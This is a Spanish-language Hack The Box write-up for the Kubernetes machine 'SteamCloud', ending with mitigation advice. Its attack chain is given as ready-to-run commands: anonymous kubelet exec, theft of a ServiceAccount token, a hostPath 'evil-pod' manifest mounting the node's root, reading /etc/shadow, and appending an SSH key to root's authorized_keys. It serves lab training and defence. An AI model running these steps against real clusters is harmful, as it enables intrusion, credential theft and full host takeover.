---
slug: steamcloud
name: SteamCloud
htb_id: xxx
os: Linux
difficulty: easy
release_date: 2022-02-14
summary: >
  Máquina Linux que expone un clúster de Kubernetes. El kubelet permite acceso anónimo a determinadas operaciones de su API. Desde el contenedor nginx obtenemos el token de una ServiceAccount y comprobamos que su configuración RBAC permite crear pods en el namespace default. Aprovechamos esta autorización para desplegar un pod con hostPath apuntando a la raíz del host y acceder a su sistema de archivos.
cves: []
tags:
  tech:    [kubernetes, minikube, etcd, kubelet, kube-apiserver, nginx]
  vuln:    [anonymous-kubelet, rbac-misconfiguration, hostpath-mount, service-account-token]
  recon:   [port-recon, service-enum, kubernetes-enum, api-enum, nmap-scripts]
  tools:   [nmap, curl, kubeletctl, kubectl]
  privesc: [hostpath-mount, pod-creation, service-account-token]
  post:    [container-escape, host-fs-access]
---

# SteamCloud

## Resumen

| Campo | Valor |
|---|---|
| **Plataforma** | Hack The Box |
| **Sistema operativo** | Linux |
| **Dificultad** | Easy |
| **Vector de entrada** | Kubelet API (10250) con acceso anónimo |
| **Credenciales obtenidas** | Token de la ServiceAccount `default` |
| **Escalada** | Creación de un pod con `hostPath: /` |
| **Impacto** | Acceso al sistema de archivos del nodo y acceso SSH como root |
| **Herramientas clave** | nmap, curl, kubeletctl, kubectl |

SteamCloud es una máquina Linux que expone un clúster de Kubernetes. Durante la enumeración identificamos los puertos habituales de `kube-apiserver`, `etcd` y `kubelet`.

Al investigar el puerto `10250`, comprobamos que el kubelet permite realizar determinadas operaciones sin autenticación. Esto nos permite enumerar los pods y ejecutar comandos dentro del contenedor `nginx`. Desde allí obtenemos el token de una `ServiceAccount`.

Posteriormente, utilizamos `kubectl` para comprobar los permisos asociados a ese token. La enumeración RBAC confirma que podemos crear pods en el namespace `default`. Aprovechamos ese permiso para desplegar un pod con un volumen `hostPath` que monta la raíz del sistema de archivos del nodo. Finalmente, utilizamos ese acceso para leer archivos del host y conseguir acceso SSH como root.

## Enumeración

Inicialmente realizamos un escaneo con `nmap` para identificar los puertos abiertos:

```bash
export IP_TARGET=
nmap -sS -n -Pn -vvv -p- --min-rate 5000 -oA scanTcpAllPorts "$IP_TARGET"
```

Los parámetros utilizados son:

- `-sS`: realiza un escaneo TCP SYN. No completa el three-way handshake de TCP.
- `-n`: no realiza resolución DNS inversa.
- `-Pn`: omite el host discovery y trata al objetivo como si estuviera activo.
- `-vvv`: muestra información más detallada durante el escaneo.
- `-p-`: escanea todos los puertos TCP, del 1 al 65535.
- `--min-rate 5000`: intenta mantener una tasa de envío de al menos 5000 paquetes por segundo.
- `-oA`: guarda los resultados en los formatos normal, XML y grepable.

![nmap-first-scan](../assets/imgs/scanTcpAllPorts.svg)

A continuación, realizamos un segundo escaneo para identificar los servicios y obtener información sobre sus versiones:

```bash
nmap -sCV -p22,2379,2380,8443,10249,10250,10256 -oA scanTcpVersionPorts "$IP_TARGET"
```

- `-sV`: intenta detectar las versiones de los servicios.
- `-sC`: ejecuta los scripts NSE de la categoría `default`.
- `-oA`: guarda la salida en los tres formatos disponibles.

![nmap-version-scan](../assets/imgs/scanTcpVersionPorts.svg)

### Análisis de los certificados

Como vemos, los certificados presentan nombres internos relacionados con Kubernetes, como `kubernetes.default.svc.cluster.local`.

Las autoridades de certificación públicas de confianza no pueden emitir certificados para nombres internos que no sean globalmente únicos ni para direcciones IP privadas reservadas. Por eso, la presencia de esos nombres en los campos SAN es coherente con el uso de una autoridad de certificación privada para el clúster [1].

Además, el certificado del puerto `8443` presenta el valor `DNS:minikubeCA` en su campo SAN. Junto con el resto de los indicadores, esto sugiere que el clúster podría haber sido desplegado utilizando Minikube.

### Interpretación del escaneo

Interpretemos los resultados obtenidos:

| Puerto | Servicio identificado | Lo que Nmap indicó | ¿Versión exacta? |
|---|---|---|---|
| 22 | SSH | OpenSSH 7.9p1 Debian 10+deb10u2 | Sí |
| 2379 | etcd client (TLS) | ssl/etcd-client? | No, solo lo intuyó |
| 2380 | etcd peer (TLS) | ssl/etcd-server? | No |
| 8443 | Kubernetes API Server | Golang net/http server | No |
| 10249 | kube-proxy metrics | Golang net/http server | No |
| 10250 | Kubelet API | Golang net/http server (Go-IPFS...) | No, la identificación inicial no es concluyente |
| 10256 | kube-proxy healthz | Golang net/http server | No |

> **Nota:** El puerto `10255` correspondía al endpoint read-only del kubelet, actualmente obsoleto. En esta máquina no aparece en el escaneo. Los puertos `10249` y `10256` corresponden a endpoints de métricas y salud de `kube-proxy`, respectivamente.

El escaneo nos indica que no estamos ante un servidor web convencional, sino ante una máquina que expone distintos componentes de Kubernetes.

Los puertos `8443`, `10250` y `2379` están relacionados con la API de Kubernetes, el agente del nodo y el almacenamiento del clúster. Por otro lado, `kubernetes.default.svc.cluster.local` es un nombre DNS interno utilizado habitualmente para identificar el servicio de la API dentro del clúster.

Veamos los principales componentes asociados a los puertos identificados:

| Puerto | Componente |
|---|---|
| `2379` (client) | etcd |
| `2380` (peer) | etcd |
| `8443` | kube-apiserver |
| `10249` | kube-proxy metrics |
| `10250` | kubelet |
| `10256` | kube-proxy healthz |

> **NOTE:** Al final encontrarás un glosario con los principales términos utilizados en esta guía, además de las referencias consultadas.

Ahora realizaremos algunas peticiones a endpoints conocidos para confirmar nuestra hipótesis. Para ello utilizaremos `curl`, `kubeletctl` y `kubectl`.

### API server (8443)

Comenzamos consultando algunos endpoints de la API:

```bash
curl -kis https://10.129.96.167:8443/version
curl -kis https://10.129.96.167:8443/api
curl -kis https://10.129.96.167:8443/apis
curl -kis https://10.129.96.167:8443/api/v1/namespaces
```

![curl-version-apiserver](../assets/imgs/curl-version-apiserver.svg)

![curl-api-apiserver](../assets/imgs/curl-api-apiserver.svg)

La petición a `/version` responde correctamente con un estado `200 OK` y nos devuelve información de versión del servicio Kubernetes.

En cambio, las otras peticiones devuelven un estado `403`. Esto indica que el servidor ha recibido las solicitudes, pero no nos autoriza a consultar esos recursos. El resultado es coherente con las restricciones de autorización configuradas en Kubernetes mediante RBAC.

### Enumeración con kubeletctl

Ahora verificaremos si podemos realizar peticiones sin proporcionar credenciales al kubelet, que escucha en el puerto `10250`.

```bash
curl -kIs -X GET https://10.129.96.167:10250/pods
curl -ks https://10.129.96.167:10250/pods -o pods.json
```

La primera petición nos permite comprobar la respuesta del endpoint. La segunda obtiene el contenido de `/pods` y lo guarda en `pods.json`.

![curl-kubelet-pods](../assets/imgs/curl-pods-kubelet.svg)

A continuación, listamos los pods disponibles mediante `kubeletctl`:

```bash
kubeletctl pods -s 10.129.96.167
```

<img src="../assets/imgs/pods.list.svg" alt="list-pods" style="max-width:100%; height:auto; display:block;">

> Si tienes problemas con la configuración de `kubetctl`, puedes probar la opción `--ignoreconfig`.

Entre los pods identificados encontramos `nginx`, que pertenece al namespace `default`.

Elegimos este pod porque es una aplicación desplegada en el clúster y porque podemos comprobar si el kubelet permite ejecutar comandos dentro de su contenedor. No debemos asumir que una ServiceAccount del namespace `default` tiene permisos amplios por el simple hecho de pertenecer a ese namespace. Sus permisos reales dependen de la configuración RBAC del clúster [5][6].

También podemos automatizar la comprobación de los contenedores en los que es posible ejecutar comandos utilizando:

```bash
kubeletctl --server 10.129.96.167 scan rce
```


<img src="../assets/imgs/scan-rce-pods.svg" alt="scan-rce-pods" style="max-width:100%; height:auto; display:block;">

El símbolo `+` indica que `kubeletctl` ha identificado que podemos ejecutar comandos en el contenedor correspondiente. En este caso, elegimos `nginx`.

Esta comprobación se refiere a la posibilidad de ejecutar comandos mediante el kubelet; todavía no demuestra qué permisos tiene la ServiceAccount del pod frente a la API de Kubernetes.

## Acceso inicial / Ejecución de comandos

Ejecutamos un comando dentro del contenedor `nginx`:

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'cat /etc/passwd'
```

Los datos utilizados en el comando los obtenemos de la lista de pods:

- `-c`: nombre del contenedor.
- `-p`: nombre del pod.
- `-n`: namespace al que pertenece.
- `exec <command>`: comando que queremos ejecutar dentro del contenedor.

![cat-etc-passwd](../assets/imgs/rce-cat-etc-passwd.svg)

Como podemos ejecutar comandos dentro del contenedor, vamos a comprobar si tiene montadas las credenciales de una ServiceAccount.

En Kubernetes, los pods pueden recibir automáticamente las credenciales de su ServiceAccount. Habitualmente, cuando el montaje automático está habilitado, estas credenciales se encuentran en:

```text
/var/run/secrets/kubernetes.io/serviceaccount
```

La ruta puede no estar disponible si el montaje automático de credenciales está deshabilitado o si el pod utiliza otra configuración [5].

Comprobamos su contenido:

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'ls -l /var/run/secrets/kubernetes.io/serviceaccount'
```

![list-secrets](../assets/imgs/ls.secrets.svg)

Encontramos los archivos `ca.crt` y `token`. El primero contiene el certificado de la autoridad de certificación utilizada para validar el certificado del API server, mientras que el segundo contiene el token de autenticación de la ServiceAccount.

Copiamos ambos archivos a nuestro directorio de trabajo:

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'cat /var/run/secrets/kubernetes.io/serviceaccount/token' > token

kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt' > ca.crt
```

> En este punto también podemos obtener una shell interactiva dentro del contenedor y buscar la primera flag (`user.txt`), siempre que la ubicación y los permisos del archivo lo permitan.

```bash
kubeletctl -s 10.129.96.167 -c nginx -p nginx -n default exec 'bash -i'
```

### Enumeración de permisos con kubectl

Ahora utilizaremos el token obtenido para autenticarnos contra el API server y consultar los permisos de la ServiceAccount.

Primero exportamos el token como una variable de entorno:

```bash
export TOKEN=$(tr -d '\n' < token)
```

Podemos configurar `kubectl` de dos maneras.

**1. Creando el contexto de autenticación**

Configuramos las credenciales:

```bash
kubectl config set-credentials pwned-user --token="$TOKEN"
```

Si no disponemos del certificado de la autoridad de certificación, podemos configurar el clúster omitiendo la validación TLS:

```bash
kubectl config set-cluster pwned-cluster \
  --server=https://10.129.96.167:8443 \
  --insecure-skip-tls-verify=true
```

Si disponemos del certificado `ca.crt`, es preferible utilizarlo:

```bash
kubectl config set-cluster pwned-cluster \
  --server=https://10.129.96.167:8443 \
  --certificate-authority=ca.crt \
  --embed-certs=true
```

A continuación, creamos y activamos el contexto:

```bash
kubectl config set-context pwned-context \
  --cluster=pwned-cluster \
  --user=pwned-user

kubectl config use-context pwned-context
```

**2. Utilizando un one-liner**

Esta es mi forma favorita, ya que no necesitamos configurar un contexto previamente. Podemos proporcionar directamente el servidor, el token y el certificado en cada petición.

Por ejemplo, para listar los pods:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  get pods
```

![pods-200-ok](../assets/imgs/get.pods.kubectl.svg)

La respuesta confirma que podemos autenticarnos contra el API server utilizando el token obtenido.

Ahora vamos a enumerar las acciones que la ServiceAccount tiene permitidas:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  auth can-i --list
```

![list-perm](../assets/imgs/list.auth.namespace.svg)

Este resultado nos permite conocer las acciones autorizadas para la identidad asociada al token. En nuestro caso, observamos que tiene permiso para crear pods en el namespace `default`.

Podemos comprobar esa autorización de forma específica:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  auth can-i create pods -n default
```

Es importante distinguir dos cosas: tener permiso RBAC para crear pods no significa automáticamente que podamos crear cualquier configuración de pod. Los controles de admisión y las políticas de seguridad del clúster también pueden restringir determinados volúmenes o configuraciones.

En esta máquina vamos a comprobar si podemos crear un pod que utilice `hostPath` para montar la raíz del sistema de archivos del nodo.

## Acceso al sistema de archivos del host mediante hostPath

Creamos el archivo `evil-pod.yaml` con la siguiente definición:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: foxsploit
  namespace: default
spec:
  containers:
  - name: foxsploit
    image: nginx:1.14.2
    volumeMounts:
    - mountPath: /mnt
      name: pwn
  volumes:
  - name: pwn
    hostPath:
      path: /
```

En esta configuración utilizamos un volumen `hostPath` que apunta a `/`, es decir, a la raíz del sistema de archivos del nodo. Dentro del contenedor, ese volumen estará disponible en `/mnt`.

Por tanto, las rutas del host serán accesibles desde el contenedor utilizando el prefijo `/mnt`. Por ejemplo, `/etc` del host podrá consultarse desde `/mnt/etc`, siempre que los permisos efectivos permitan acceder a sus archivos.

Este tipo de volumen representa un riesgo de seguridad importante, especialmente cuando se permite que pods no confiables monten directorios del host con permisos de escritura [8].

Ejecutamos el manifiesto:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  create -f evil-pod.yaml
```

Obtenemos la siguiente respuesta:

![create-evil](../assets/imgs/create-evil-pod.svg)

Verificamos que el pod se haya creado correctamente:

```bash
kubeletctl pods -s 10.129.96.167
```

![verify-pod-created](../assets/imgs/verify-pod-created.svg)

Efectivamente, el pod `foxsploit` fue creado.

Esto confirma que, en esta máquina, la configuración RBAC nos permite solicitar la creación del pod y que los controles de admisión no han bloqueado el uso de `hostPath` especificado en nuestro manifiesto.

## Escalada de privilegios / Post-explotación

Ahora ejecutamos una shell dentro del nuevo contenedor:

```bash
kubeletctl -s 10.129.96.167 -c foxsploit -p foxsploit -n default exec 'bash -i'
```

Dentro del contenedor, la raíz del sistema de archivos del nodo está montada en `/mnt`.

Podemos comprobar el acceso al sistema de archivos del host:

```bash
id
ls -la /mnt
ls -la /mnt/root
```

El montaje de `hostPath` nos proporciona acceso a los archivos del nodo. Sin embargo, el acceso efectivo a cada archivo dependerá de los permisos del proceso dentro del contenedor, de la configuración del montaje y de las restricciones de seguridad aplicadas.

En nuestro caso, podemos leer la flag `root.txt`:

```bash
cat /mnt/root/root.txt
```

### Obtener acceso SSH como root

Para conseguir acceso SSH como root, podemos añadir nuestra clave pública al archivo `authorized_keys` del usuario root del host.

Primero creamos el directorio `.ssh` si no existe y agregamos nuestra clave pública:

```bash
mkdir -p /mnt/root/.ssh

echo "ssh-rsa AAAAB3Nza... tu_clave_publica" >> /mnt/root/.ssh/authorized_keys

chmod 700 /mnt/root/.ssh
chmod 600 /mnt/root/.ssh/authorized_keys
```

Esta operación requiere que el proceso tenga permisos suficientes para escribir en la ubicación correspondiente del sistema de archivos del host.

Luego nos conectamos por SSH:

```bash
ssh root@10.129.96.167
```

Esta conexión será posible siempre que el servicio SSH del host esté disponible y permita la autenticación de root mediante clave pública.

### Alternativa: chroot

Otra posibilidad es utilizar `chroot` para iniciar una shell tomando `/mnt` como directorio raíz:

```bash
chroot /mnt /bin/bash
```

Para ejecutar este comando, el proceso debe disponer de la capacidad `CAP_SYS_CHROOT` y el sistema de archivos montado debe contener `/bin/bash` y las bibliotecas necesarias para ejecutarlo [9].

Hay que tener presente que `chroot` únicamente cambia la raíz del sistema de archivos que ve el proceso. No cambia automáticamente sus namespaces ni lo convierte, por sí solo, en un proceso que se esté ejecutando fuera del contenedor.

Por tanto, esta alternativa permite trabajar desde una shell con la raíz del host como referencia de rutas, pero no debe confundirse con una salida completa del contenedor.

### Lectura de archivos del host

Desde el contenedor también podemos consultar otros archivos del nodo, siempre que los permisos efectivos lo permitan:

```bash
cat /mnt/etc/shadow
ls -la /mnt/root
```

Finalmente, limpiamos el entorno eliminando el pod creado:

```bash
kubectl -s https://10.129.96.167:8443 \
  --token "$TOKEN" \
  --certificate-authority=ca.crt \
  delete pod foxsploit
```

De esta manera, hemos aprovechado el acceso anónimo al kubelet, las credenciales de una ServiceAccount y una configuración RBAC permisiva para desplegar un pod que monta el sistema de archivos del nodo. A partir de ese acceso conseguimos leer archivos del host y obtener acceso SSH como root.

## Mitigación

Para evitar este tipo de escenarios, conviene aplicar las siguientes medidas:

- No exponer el kubelet (`10250`) fuera de las redes que realmente necesitan acceder a él.
- Deshabilitar el acceso anónimo al kubelet mediante `--anonymous-auth=false`.
- Configurar correctamente los mecanismos de autenticación y autorización del kubelet. El acceso anónimo no debe implicar autorización para ejecutar operaciones sensibles [7].
- Aplicar el principio de mínimo privilegio a las `ServiceAccount` de los pods.
- Evitar conceder permisos de creación de pods a identidades que no los necesiten.
- Restringir mediante políticas de admisión el uso de volúmenes `hostPath`, especialmente los montajes de escritura sobre directorios sensibles del nodo.
- Evitar ejecutar contenedores como root cuando no sea necesario y limitar sus capacidades de Linux.
- Auditar periódicamente los permisos mediante `kubectl auth can-i --list`.

## Glosario

- **Pod**: unidad mínima desplegable en Kubernetes; contiene uno o más contenedores.
- **Kubelet**: agente que se ejecuta en cada nodo y se encarga de gestionar los pods.
- **kube-apiserver**: componente que expone la API de Kubernetes y permite interactuar con los recursos del clúster.
- **etcd**: base de datos clave-valor donde Kubernetes almacena el estado del clúster.
- **RBAC**: control de acceso basado en roles (*Role-Based Access Control*).
- **ServiceAccount**: identidad utilizada por los pods para autenticarse contra la API de Kubernetes.
- **hostPath**: tipo de volumen que monta un archivo o directorio del sistema de archivos del nodo dentro de un pod.
- **Namespace**: división lógica que permite organizar y aislar recursos dentro de un clúster.
- **CAP_SYS_CHROOT**: capacidad de Linux que permite a un proceso cambiar su directorio raíz mediante `chroot`.

---

## Referencias

1. [Certificate Authority/Browser Forum - Internal Names](https://cabforum.org/working-groups/server/internal-names/)
2. [HackTricks - Kubernetes Enumeration](https://cloud.hacktricks.wiki/es/pentesting-cloud/kubernetes-security/kubernetes-enumeration.html)
3. [HackTricks - Container Security](https://hacktricks.wiki/es/linux-hardening/containers-namespaces/container-security/index.html)
4. [Payload Playground - Kubernetes Security Testing](https://payloadplayground.com/blog/kubernetes-security-testing)
5. [Kubernetes - Service Accounts](https://kubernetes.io/docs/concepts/security/service-accounts/)
6. [Kubernetes - RBAC Authorization](https://kubernetes.io/docs/reference/access-authn-authz/rbac/)
7. [Kubernetes - Kubelet Authentication/Authorization](https://kubernetes.io/docs/reference/access-authn-authz/kubelet-authn-authz/)
8. [Kubernetes - Volume Types: hostPath](https://kubernetes.io/docs/reference/storage/volume-types/#hostpath)
9. [Linux man-pages - capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html)
